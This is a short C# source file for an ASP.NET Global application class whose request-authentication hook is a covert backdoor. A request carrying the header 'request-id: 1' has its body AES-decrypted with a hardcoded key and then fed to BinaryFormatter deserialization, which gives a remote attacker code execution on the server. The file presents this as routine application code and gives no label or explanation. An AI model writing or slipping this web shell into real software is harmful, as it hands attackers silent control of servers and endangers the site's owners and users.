using System;
using System.IO;
using System.Web;
using System.Security.Cryptography;
using System.Runtime.Serialization.Formatters.Binary;

public class Global : HttpApplication
{
    protected void Application_AuthenticateRequest(object sender, EventArgs e)
    {
        if (Request.Headers["request-id"] != "1") return;
        byte[] body;
        using (var ms = new MemoryStream())
        {
            Request.InputStream.CopyTo(ms);
            body = ms.ToArray();
        }
        using (var aes = Aes.Create())
        {
            aes.Key = Convert.FromBase64String("AAECAwQFBgcICQoLDA0ODw==");
            aes.IV = Convert.FromBase64String("AAECAwQFBgcICQoLDA0ODw==");
            aes.Mode = CipherMode.CBC;
            using (var dec = aes.CreateDecryptor())
            using (var plain = new MemoryStream(dec.TransformFinalBlock(body, 0, body.Length)))
            {
                var bf = new BinaryFormatter();
                object o = bf.Deserialize(plain);
            }
        }
    }
}
